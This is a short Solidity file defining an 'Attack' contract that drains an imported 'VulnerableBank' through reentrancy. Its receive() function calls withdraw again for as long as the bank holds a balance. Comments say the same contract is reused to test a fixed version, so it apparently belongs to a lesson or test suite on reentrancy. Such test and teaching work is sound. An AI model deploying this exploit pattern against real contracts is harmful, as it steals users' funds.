// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./VulnerableBank.sol"; // Reuse for fixed by changing import to FixedBank.sol in fixed test

contract Attack {
    VulnerableBank public bank; // Change to FixedBank for fixed test

    constructor(address _bankAddress) {
        bank = VulnerableBank(_bankAddress);
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance > 0) {
            bank.withdraw();
        }
    }
}